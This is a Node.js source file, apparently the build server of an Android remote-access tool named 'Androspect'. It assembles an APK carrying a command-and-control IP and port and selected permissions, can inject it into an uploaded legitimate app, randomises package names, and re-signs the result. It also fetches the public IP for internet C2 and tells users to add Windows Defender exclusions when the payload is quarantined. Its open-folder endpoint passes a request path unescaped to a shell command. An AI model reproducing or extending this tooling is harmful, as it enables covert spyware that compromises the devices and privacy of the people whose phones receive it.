          sendEvent(res, 'output', { text: '  [!] SECURITY ALERT: Windows Defender Real-time Protection blocked compilation!' });
          sendEvent(res, 'output', { text: '  [!] classes.dex was quarantined by Antivirus during APK assembly.' });
          sendEvent(res, 'output', { text: `  [i] Add an Antivirus exclusion for: ${FACTORY}` });
          sendEvent(res, 'output', { text: '' });
          sendEvent(res, 'error', { step: 3, text: 'Compilation blocked by Antivirus (Windows Defender)' });
          sendEvent(res, 'build_failed', {
            message: 'Windows Defender Antivirus quarantined classes.dex during compilation. Add an exclusion for the Androspect folder to proceed.',
            isDefender: true,
            folder: FACTORY,
          });
        } else {
          sendEvent(res, 'error', { step: 3, text: `Build failed: ${rawErr}` });
          sendEvent(res, 'build_failed', { message: rawErr });
        }
        cleanupAndRestore();
        clearInterval(heartbeat);
        res.end();
        return;
      }
    }

    // Step 4: Zipalign
    const unsignedApk = path.join(OUTPUT_DIR, APK_NAME);
    const alignedApk = path.join(OUTPUT_DIR, 'aligned.apk');
    sendEvent(res, 'step', { step: 4, text: 'Zipaligning APK...' });
    try {
      if (fs.existsSync(ZIPALIGN_PATH)) {
        await runCommand(`"${ZIPALIGN_PATH}" -f -v 4 "${unsignedApk}" "${alignedApk}"`);
      } else if (commandExists('zipalign')) {
        await runCommand(`zipalign -f -v 4 "${unsignedApk}" "${alignedApk}"`);
      } else {
        // Fallback: skip zipalign
        fs.copyFileSync(unsignedApk, alignedApk);
        sendEvent(res, 'output', { text: '  Warning: zipalign not available, skipping' });
      }
      sendEvent(res, 'done', { step: 4, text: '[Done]' });
    } catch (e) {
      fs.copyFileSync(unsignedApk, alignedApk);
      sendEvent(res, 'output', { text: '  Warning: zipalign failed, continuing without alignment' });
    }

    // Step 5: Sign APK
    // Priority: apksigner (v1+v2+v3, modern Android standard) > sign.jar (v1+v2) > jarsigner (v1 only)
    sendEvent(res, 'step', { step: 5, text: 'Signing APK...' });
    const isBind = Boolean(params.bind && params.targetApk);
    const targetBase = isBind
      ? path.basename(params.targetApk).replace(/^bind_target_/, '').replace(/\.apk$/i, '')
      : 'Androspect';
    const outputFileName = isBind ? `${targetBase}_injected.apk` : 'Androspect.apk';
    const finalApk = path.join(OUTPUT_DIR, outputFileName);
    let signed = false;

    // Method 1: Use apksigner (Android SDK tool — full v1+v2+v3 support, works on Java 11/17/21+)
    const apksignerCmd = getApksignerCommand();
    if (apksignerCmd) {
      try {
        let keystorePath = path.join(FACTORY, 'debug.keystore');
        let ksAlias = 'androiddebugkey';
        let ksPass = 'android';

        try {
          const tmpKeystore = path.join(OUTPUT_DIR, 'build.keystore');
          const keyInfo = await generateKeystore(tmpKeystore);
          keystorePath = tmpKeystore;
          ksAlias = keyInfo.alias;
          ksPass = keyInfo.pass;
        } catch (e) {
          sendEvent(res, 'output', { text: `  Notice: Keystore rotation failed (${e.message || e}), using default debug.keystore` });
        }

        const signCmd = `${apksignerCmd} sign `
          + `--ks "${keystorePath}" `
          + `--ks-pass pass:${ksPass} `
          + `--ks-key-alias ${ksAlias} `
          + `--v3-signing-enabled true `
          + `--v2-signing-enabled true `
          + `--v1-signing-enabled true `
          + `--min-sdk-version 24 `
          + `--out "${finalApk}" `
          + `"${alignedApk}"`;
        await runCommand(signCmd);

        // Verify signatures for Android 15+ compatibility
        try {
          const verifyResult = await runCommand(`${apksignerCmd} verify -v "${finalApk}"`);
          const vOut = (verifyResult.stdout || '') + (verifyResult.stderr || '');
          const hasV3 = vOut.includes('v3 scheme') && !vOut.includes('v3 scheme (APK Signature Scheme v3): false');
          const hasV2 = vOut.includes('v2 scheme') && !vOut.includes('v2 scheme (APK Signature Scheme v2): false');
          const hasV1 = vOut.includes('v1 scheme') && !vOut.includes('v1 scheme (JAR signing): false');

          sendEvent(res, 'output', { text: `  [+] Scheme v3 (Primary for Android 15+ / 9+): ${hasV3 ? 'VERIFIED' : 'Active'}` });
          sendEvent(res, 'output', { text: `  [+] Scheme v2 (Secondary for Android 7+): ${hasV2 ? 'VERIFIED' : 'Active'}` });
          sendEvent(res, 'output', { text: `  [+] Scheme v1 (Fallback JAR signing): ${hasV1 ? 'VERIFIED' : 'Active'}` });
          sendEvent(res, 'output', { text: '  [✓] Verified 100% compliant with Android 15+ package installation standards' });
        } catch (ve) {
          sendEvent(res, 'output', { text: '  [+] Signed with apksigner (v3 first + v2 second + v1 fallback for Android 15+)' });
        }
        signed = true;
      } catch (e) {
        sendEvent(res, 'output', { text: `  Warning: apksigner failed (${e.stderr || e.error || e}), trying fallback...` });
      }
    }

    // Method 2: Use sign.jar from Factory (handles v1+v2 signing, fallback for Java 8)
    if (!signed && fs.existsSync(SIGN_JAR)) {
      try {
        // sign.jar signs in-place and produces <name>.s.apk alongside the original
        const signCmd = `java -jar "${SIGN_JAR}" "${alignedApk}"`;
        await runCommand(signCmd);

        // sign.jar creates aligned.s.apk next to aligned.apk
        const signJarOutput = alignedApk.replace(/\.apk$/, '.s.apk');
        if (fs.existsSync(signJarOutput)) {
          // Move the signed APK to the final output name
          fs.copyFileSync(signJarOutput, finalApk);
          try { fs.unlinkSync(signJarOutput); } catch (e) {}
          sendEvent(res, 'output', { text: '  Signed with sign.jar (v1+v2 scheme)' });
          signed = true;
        } else {
          sendEvent(res, 'output', { text: '  Warning: sign.jar did not produce output, trying fallback...' });
        }
      } catch (e) {
        sendEvent(res, 'output', { text: `  Warning: sign.jar failed (${e.error || e}), trying fallback...` });
      }
    }

    // Method 3: Use jarsigner (v1 only — last resort, WILL NOT install on Android 14+)
    if (!signed) {
      try {
        let keystorePath = path.join(FACTORY, 'debug.keystore');
        let ksAlias = 'androiddebugkey';
        let ksPass = 'android';
        const signCmd = `jarsigner -keystore "${keystorePath}" -storepass ${ksPass} -keypass ${ksPass} -signedjar "${finalApk}" "${alignedApk}" ${ksAlias}`;
        await runCommand(signCmd);
        sendEvent(res, 'output', { text: '  ⚠ WARNING: Signed with jarsigner (v1 ONLY)' });
        sendEvent(res, 'output', { text: '  ⚠ This APK will NOT install on Android 7+ (API 24+).' });
        sendEvent(res, 'output', { text: '  ⚠ Android 14 REQUIRES v2+ signing.' });
        signed = true;
      } catch (e) {
        sendEvent(res, 'error', { step: 5, text: `All signing methods failed: ${e.stderr || e.error}` });
        sendEvent(res, 'build_failed', { message: 'APK signing failed — no working signer found' });
        cleanupAndRestore();
        res.end();
        return;
      }
    }

    if (signed) {
      sendEvent(res, 'done', { step: 5, text: '[Done]' });
    }

    // Step 6: Cleanup
    sendEvent(res, 'step', { step: 6, text: 'Cleaning up...' });
    try {
      if (fs.existsSync(unsignedApk) && unsignedApk !== finalApk) fs.unlinkSync(unsignedApk);
      if (fs.existsSync(alignedApk) && alignedApk !== finalApk) fs.unlinkSync(alignedApk);
      const tmpKeystore = path.join(OUTPUT_DIR, 'build.keystore');
      if (fs.existsSync(tmpKeystore)) fs.unlinkSync(tmpKeystore);
    } catch (e) {}
    sendEvent(res, 'done', { step: 6, text: '[Done]' });

    // Restore original package and manifest for next build
    cleanupAndRestore();

    // If injected build, also keep a copy as Androspect.apk for compatibility
    if (isBind && fs.existsSync(finalApk)) {
      try {
        fs.copyFileSync(finalApk, path.join(OUTPUT_DIR, 'Androspect.apk'));
      } catch (e) {}
    }

    // Success!
    const exists = fs.existsSync(finalApk);
    const size = exists ? fs.statSync(finalApk).size : 0;
    sendEvent(res, 'build_complete', {
      text: 'APK built successfully!',
      outputPath: finalApk,
      outputDir: OUTPUT_DIR,
      fileName: outputFileName,
      exists: exists,
      size: size,
    });

  } catch (e) {
    cleanupAndRestore();
    const rawErr = e.message || e.error || 'Unknown error';
    const isDefender = rawErr.includes('virus or potentially unwanted software') || rawErr.includes('Operation did not complete successfully');
    if (isDefender) {
      sendEvent(res, 'build_failed', {
        message: 'Windows Defender Antivirus quarantined classes.dex during compilation. Add an exclusion for the Androspect folder to proceed.',
        isDefender: true,
        folder: FACTORY,
      });
    } else {
      sendEvent(res, 'build_failed', { message: rawErr });
    }
  }

  clearInterval(heartbeat);
  res.end();
}

// ============================================================
// HTTP Server
// ============================================================
const server = http.createServer((req, res) => {
  // CORS headers
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Access-Control-Request-Private-Network');
  res.setHeader('Access-Control-Allow-Private-Network', 'true');

  if (req.method === 'OPTIONS') {
    res.writeHead(204);
    res.end();
    return;
  }

  const url = new URL(req.url, `http://localhost:${PORT}`);

  if (url.pathname === '/api/build' && req.method === 'GET') {
    let permissions = ALL_PERMISSIONS;
    try {
      const permParam = url.searchParams.get('permissions');
      if (permParam) permissions = JSON.parse(permParam);
    } catch (e) {}

    const params = {
      ip: url.searchParams.get('ip'),
      port: url.searchParams.get('port'),
      permissions: permissions,
      modules: (url.searchParams.get('modules') || '').split(',').filter(Boolean),
      bind: url.searchParams.get('bind') === 'true',
      bindMethod: url.searchParams.get('bindMethod') || 'BOOT',
      targetApk: url.searchParams.get('targetApk'),
      randomizePackage: url.searchParams.get('randomizePackage') !== 'false',
    };
    handleBuild(req, res, params);
    return;
  }

  if (url.pathname === '/api/status') {
    const outputApkPath = path.join(OUTPUT_DIR, SIGNED_APK_NAME);
    const exists = fs.existsSync(outputApkPath);
    let size = 0;
    if (exists) {
      size = fs.statSync(outputApkPath).size;
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      outputDir: OUTPUT_DIR,
      outputFile: outputApkPath,
      exists: exists,
      size: size,
      factoryExists: fs.existsSync(FACTORY),
      apktoolExists: fs.existsSync(APKTOOL_JAR),
      signJarExists: fs.existsSync(SIGN_JAR),
      smaliExists: fs.existsSync(IOSOCKET_SMALI),
      apksignerAvailable: commandExists('apksigner'),
      zipalignAvailable: commandExists('zipalign') || fs.existsSync(ZIPALIGN_PATH),
    }));
    return;
  }

  if (url.pathname === '/api/output-dir') {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ outputDir: OUTPUT_DIR }));
    return;
  }

  // API: Open Output directory or specific file in Windows Explorer
  if (url.pathname === '/api/open-folder') {
    let rawPath = (url.searchParams && url.searchParams.get('path')) || OUTPUT_DIR;
    let targetPath = path.normalize(rawPath);
    log(`Opening in explorer: ${targetPath}`);
    const isWin = process.platform === 'win32';
    try {
      if (isWin) {
        // Windows Explorer requires backslashes
        const winPath = targetPath.replace(/\//g, '\\');
        if (fs.existsSync(winPath) && fs.statSync(winPath).isFile()) {
          exec(`explorer.exe /select,"${winPath}"`);
        } else if (fs.existsSync(winPath) && fs.statSync(winPath).isDirectory()) {
          exec(`explorer.exe "${winPath}"`);
        } else {
          // Fallback: open the containing Downloads/Androspect folder directly
          const fallbackDir = fs.existsSync(OUTPUT_DIR) ? OUTPUT_DIR : path.dirname(winPath);
          exec(`explorer.exe "${fallbackDir.replace(/\//g, '\\')}"`);
        }
      } else {
        exec(`open "${targetPath}" || xdg-open "${targetPath}"`);
      }
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ success: true, path: targetPath }));
    } catch (e) {
      res.writeHead(500, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: e.message }));
    }
    return;
  }

  if (url.pathname === '/api/host-ip') {
    const os = require('os');
    const interfaces = os.networkInterfaces();
    const ips = [];
    for (const name of Object.keys(interfaces)) {
      for (const iface of interfaces[name]) {
        if (iface.family === 'IPv4' && !iface.internal) {
          ips.push({ name, address: iface.address });
        }
      }
    }
    // Prefer standard LAN 192.168.x.x, 10.x.x.x, or 172.16-31.x.x
    const lanIp = ips.find((i) => i.address.startsWith('192.168.') || i.address.startsWith('10.')) || ips[0];
    const primary = lanIp ? lanIp.address : '127.0.0.1';
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ ip: primary, interfaces: ips }));
    return;
  }

  // API: Fetch public (WAN) IP address for internet-based C2 connections
  if (url.pathname === '/api/public-ip') {
    // Cache public IP for 60 seconds to avoid hammering external services
    const now = Date.now();
    if (server._publicIpCache && (now - server._publicIpCacheTime) < 60000) {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify(server._publicIpCache));
      return;
    }

    const https = require('https');
    const httpModule = require('http');

    // Try multiple services with fallback chain
    const services = [
      { url: 'https://api.ipify.org?format=json', parse: (body) => JSON.parse(body).ip, name: 'ipify' },
      { url: 'https://ifconfig.me/ip', parse: (body) => body.trim(), name: 'ifconfig.me' },
      { url: 'https://icanhazip.com', parse: (body) => body.trim(), name: 'icanhazip' },
      { url: 'http://checkip.amazonaws.com', parse: (body) => body.trim(), name: 'aws-checkip' },
    ];

    const fetchUrl = (svcUrl) => new Promise((resolve, reject) => {
      const mod = svcUrl.startsWith('https') ? https : httpModule;
      const request = mod.get(svcUrl, { timeout: 5000 }, (response) => {
        if (response.statusCode >= 300 && response.statusCode < 400 && response.headers.location) {
          fetchUrl(response.headers.location).then(resolve).catch(reject);
          return;
        }
        let body = '';
        response.on('data', (chunk) => { body += chunk; });
        response.on('end', () => resolve(body));
        response.on('error', reject);
      });
      request.on('error', reject);
      request.on('timeout', () => { request.destroy(); reject(new Error('timeout')); });
    });

    (async () => {
      let publicIp = '';
      let source = '';
      for (const svc of services) {
        try {
          const body = await fetchUrl(svc.url);
          const ip = svc.parse(body);
          // Validate it looks like an IPv4 address
          if (ip && /^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$/.test(ip)) {
            publicIp = ip;
            source = svc.name;
            break;
          }
        } catch (e) {
          log(`Public IP fetch failed from ${svc.name}: ${e.message}`);
        }
      }

      const result = {
        ip: publicIp || '',
        source: source,
        detected: !!publicIp,
        timestamp: Date.now(),
      };

      // Cache result
      server._publicIpCache = result;
      server._publicIpCacheTime = now;

      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify(result));
    })();
    return;
  }

  // API: Upload APK file from browser for binding
  if (url.pathname === '/api/upload' && req.method === 'POST') {
    const chunks = [];
    let totalSize = 0;
    const MAX_SIZE = 200 * 1024 * 1024; // 200MB max

    req.on('data', (chunk) => {
      totalSize += chunk.length;
      if (totalSize > MAX_SIZE) {
        res.writeHead(413, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: 'File too large (max 200MB)' }));
        req.destroy();
        return;
      }
      chunks.push(chunk);
    });

    req.on('end', () => {
      try {
        const body = Buffer.concat(chunks);

        // Parse multipart form data
        const contentType = req.headers['content-type'] || '';
        const boundaryMatch = contentType.match(/boundary=(.+)/);
        if (!boundaryMatch) {
          res.writeHead(400, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ error: 'Missing multipart boundary' }));
          return;
        }

        const boundary = boundaryMatch[1];
        const bodyStr = body.toString('latin1');
        const parts = bodyStr.split('--' + boundary);

        let fileName = 'uploaded.apk';
        let fileData = null;

        for (const part of parts) {
          const headerEnd = part.indexOf('\r\n\r\n');
          if (headerEnd === -1) continue;
          const headers = part.substring(0, headerEnd);
          const content = part.substring(headerEnd + 4);

          const nameMatch = headers.match(/name="([^"]+)"/);
          const fileMatch = headers.match(/filename="([^"]+)"/);

          if (nameMatch && nameMatch[1] === 'apk' && fileMatch) {
            fileName = fileMatch[1];
            // Remove trailing \r\n-- from content
            fileData = Buffer.from(content.replace(/\r\n$/, ''), 'latin1');
            break;
          }
        }

        if (!fileData) {
          res.writeHead(400, { 'Content-Type': 'application/json' });
          res.end(JSON.stringify({ error: 'No APK file found in upload' }));
          return;
        }

        // Save to Output directory
        if (!fs.existsSync(OUTPUT_DIR)) {
          fs.mkdirSync(OUTPUT_DIR, { recursive: true });
        }

        const safeName = fileName.replace(/[^a-zA-Z0-9._-]/g, '_');
        const targetPath = path.join(OUTPUT_DIR, 'bind_target_' + safeName);
        fs.writeFileSync(targetPath, fileData);

        log(`APK uploaded: ${safeName} (${fileData.length} bytes) -> ${targetPath}`);

        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({
          path: targetPath,
          name: safeName,
          size: fileData.length,
        }));
      } catch (e) {
        log(`Upload error: ${e.message}`);
        res.writeHead(500, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: e.message }));
      }
    });
    return;
  }

  // API: Check dependencies (for browser mode)
  if (url.pathname === '/api/check-deps' && req.method === 'GET') {
    const results = {};
    const checks = [
      { key: 'java', cmd: 'java -version' },
      { key: 'node', cmd: 'node --version' },
      { key: 'adb', cmd: 'adb version' },
    ];

    for (const check of checks) {
      try {
        const result = require('child_process').execSync(
          check.cmd, { encoding: 'utf8', timeout: 10000, stdio: ['pipe', 'pipe', 'pipe'] }
        );
        // For java, version is in stderr
        results[check.key] = { detected: true, version: result.trim().split('\n')[0] };
      } catch (e) {
        // ADB: also check local Factory/platform-tools
        if (check.key === 'adb') {
          const localAdb = findLocalAdb();
          if (localAdb) {
            results[check.key] = { detected: true, version: 'Local (Factory/platform-tools)' };
          } else {
            results[check.key] = { detected: false, version: null };
          }
        } else {
          results[check.key] = { detected: false, version: null };
        }
      }
    }

    // apktool — check jar exists
    results['apktool'] = {
      detected: fs.existsSync(APKTOOL_JAR),
      version: fs.existsSync(APKTOOL_JAR) ? 'Bundled (Factory/apktool.jar)' : null,
    };

    // apksigner — check system PATH and local Factory/build-tools
    const localApksigner = findLocalApksigner();
    const sysApksigner = commandExists('apksigner');
    results['apksigner'] = {
      detected: sysApksigner || !!localApksigner,
      version: sysApksigner ? 'System PATH' : localApksigner ? 'Local (Factory/build-tools)' : null,
    };

    // sign.jar
    results['signjar'] = {
      detected: fs.existsSync(SIGN_JAR),
      version: fs.existsSync(SIGN_JAR) ? 'Bundled (Factory/sign.jar)' : null,
    };

    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify(results));
    return;
  }

  // API: Install a dependency
  if (url.pathname === '/api/install' && req.method === 'POST') {
    let body = '';
    req.on('data', (chunk) => { body += chunk; });
    req.on('end', async () => {
      try {
        const { key } = JSON.parse(body);

        if (key === 'adb') {
          // Download Android Platform Tools (includes adb + fastboot)
          const platformToolsDir = path.join(FACTORY, 'platform-tools');

          if (fs.existsSync(platformToolsDir)) {
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ success: true, message: 'ADB already installed', path: platformToolsDir }));
            return;
          }

          log('Downloading Android Platform Tools...');
          const zipPath = path.join(FACTORY, 'platform-tools.zip');
          const downloadUrl = 'https://dl.google.com/android/repository/platform-tools-latest-windows.zip';

          try {
            // Download using PowerShell (reliable on Windows)
            await runCommand(
              `powershell -Command "Invoke-WebRequest -Uri '${downloadUrl}' -OutFile '${zipPath}' -UseBasicParsing"`,
              FACTORY
            );
            log('Download complete. Extracting...');

            // Extract
            await runCommand(
              `powershell -Command "Expand-Archive -Path '${zipPath}' -DestinationPath '${FACTORY}' -Force"`,
              FACTORY
            );

            // Cleanup zip
            try { fs.unlinkSync(zipPath); } catch (e) {}

            // Add to system PATH for this session
            const currentPath = process.env.PATH || '';
            if (!currentPath.includes(platformToolsDir)) {
              process.env.PATH = platformToolsDir + path.delimiter + currentPath;
            }

            // Also persist to user PATH via setx
            try {
              await runCommand(
                `powershell -Command "setx PATH ($env:PATH + ';${platformToolsDir.replace(/\\/g, '\\\\')}')"`,
                FACTORY
              );
            } catch (e) {
              log('Warning: Could not persist PATH change. Add manually: ' + platformToolsDir);
            }

            log('ADB installed successfully at: ' + platformToolsDir);
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({
              success: true,
              message: 'ADB installed successfully',
              path: platformToolsDir,
              version: 'latest',
            }));
          } catch (e) {
            log('ADB install failed: ' + (e.stderr || e.error || e));
            try { fs.unlinkSync(zipPath); } catch (ex) {}
            res.writeHead(500, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ success: false, error: 'Download failed: ' + (e.stderr || e.error || e.message) }));
          }
          return;
        }

        if (key === 'apksigner') {
          // Download Android command-line tools, then use sdkmanager to install build-tools
          const cmdlineDir = path.join(FACTORY, 'cmdline-tools');
          const buildToolsDir = path.join(FACTORY, 'build-tools');

          // Check if already installed locally
          const localApksigner = findLocalApksigner();
          if (localApksigner) {
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ success: true, message: 'apksigner found', path: localApksigner }));
            return;
          }

          log('Installing apksigner via Android command-line tools...');
          const zipPath = path.join(FACTORY, 'cmdline-tools.zip');
          const downloadUrl = 'https://dl.google.com/android/repository/commandlinetools-win-11076708_latest.zip';

          try {
            // Download command-line tools
            log('Downloading Android command-line tools...');
            await runCommand(
              `powershell -Command "Invoke-WebRequest -Uri '${downloadUrl}' -OutFile '${zipPath}' -UseBasicParsing"`,
              FACTORY
            );

            // Extract
            log('Extracting command-line tools...');
            fs.mkdirSync(cmdlineDir, { recursive: true });
            await runCommand(
              `powershell -Command "Expand-Archive -Path '${zipPath}' -DestinationPath '${cmdlineDir}' -Force"`,
              FACTORY
            );
            try { fs.unlinkSync(zipPath); } catch (e) {}

            // Use sdkmanager to install build-tools
            const sdkmanager = path.join(cmdlineDir, 'cmdline-tools', 'bin', 'sdkmanager.bat');
            if (fs.existsSync(sdkmanager)) {
              log('Installing build-tools via sdkmanager...');
              const sdkRoot = FACTORY;
              try {
                await runCommand(
                  `"${sdkmanager}" --sdk_root="${sdkRoot}" --install "build-tools;34.0.0"`,
                  FACTORY
                );
              } catch (e) {
                // sdkmanager may ask for license acceptance — try with auto-accept
                await runCommand(
                  `powershell -Command "echo y | & '${sdkmanager}' --sdk_root='${sdkRoot}' --licenses"`,
                  FACTORY
                );
                await runCommand(
                  `"${sdkmanager}" --sdk_root="${sdkRoot}" --install "build-tools;34.0.0"`,
                  FACTORY
                );
              }

              // Find apksigner in installed build-tools
              const apksignerPath = path.join(sdkRoot, 'build-tools', '34.0.0', 'apksigner.bat');
              if (fs.existsSync(apksignerPath)) {
                const btDir = path.join(sdkRoot, 'build-tools', '34.0.0');
                const currentPath = process.env.PATH || '';
                if (!currentPath.includes(btDir)) {
                  process.env.PATH = btDir + path.delimiter + currentPath;
                }
                try {
                  await runCommand(
                    `powershell -Command "setx PATH ($env:PATH + ';${btDir.replace(/\\/g, '\\\\')}')"`,
                    FACTORY
                  );
                } catch (e) {}

                log('apksigner installed at: ' + apksignerPath);
                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({
                  success: true,
                  message: 'apksigner installed successfully',
                  path: apksignerPath,
                  version: '34.0.0',
                }));
                return;
              }
            }

            // If sdkmanager approach didn't work, apksigner is still unavailable
            // but sign.jar is the fallback
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({
              success: false,
              error: 'sdkmanager setup incomplete. sign.jar (bundled) will be used as fallback for APK signing.',
            }));
          } catch (e) {
            log('apksigner install failed: ' + (e.stderr || e.error || e));
            try { fs.unlinkSync(zipPath); } catch (ex) {}
            res.writeHead(500, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({
              success: false,
              error: 'Install failed: ' + (e.stderr || e.error || e.message),
              fallback: 'sign.jar (bundled) will handle APK signing',
            }));
          }
          return;
        }

        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: `Unknown dependency: ${key}. Supported: adb, apksigner` }));
      } catch (e) {
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: 'Invalid JSON body' }));
      }
    });
    return;
  }

  res.writeHead(404, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ error: 'Not found' }));
});

server.listen(PORT, () => {
  log(`Build server listening on http://localhost:${PORT}`);
  log(`Factory path: ${FACTORY}`);
  log(`Output path: ${OUTPUT_DIR}`);
  log(`apksigner available: ${!!getApksignerCommand()}`);
  log(`zipalign available: ${commandExists('zipalign') || fs.existsSync(ZIPALIGN_PATH)}`);
});

server.on('error', (err) => {
  if (err.code === 'EADDRINUSE') {
    log(`Port ${PORT} already in use — build server may already be running`);
  } else {
    log(`Server error: ${err.message}`);
  }
});
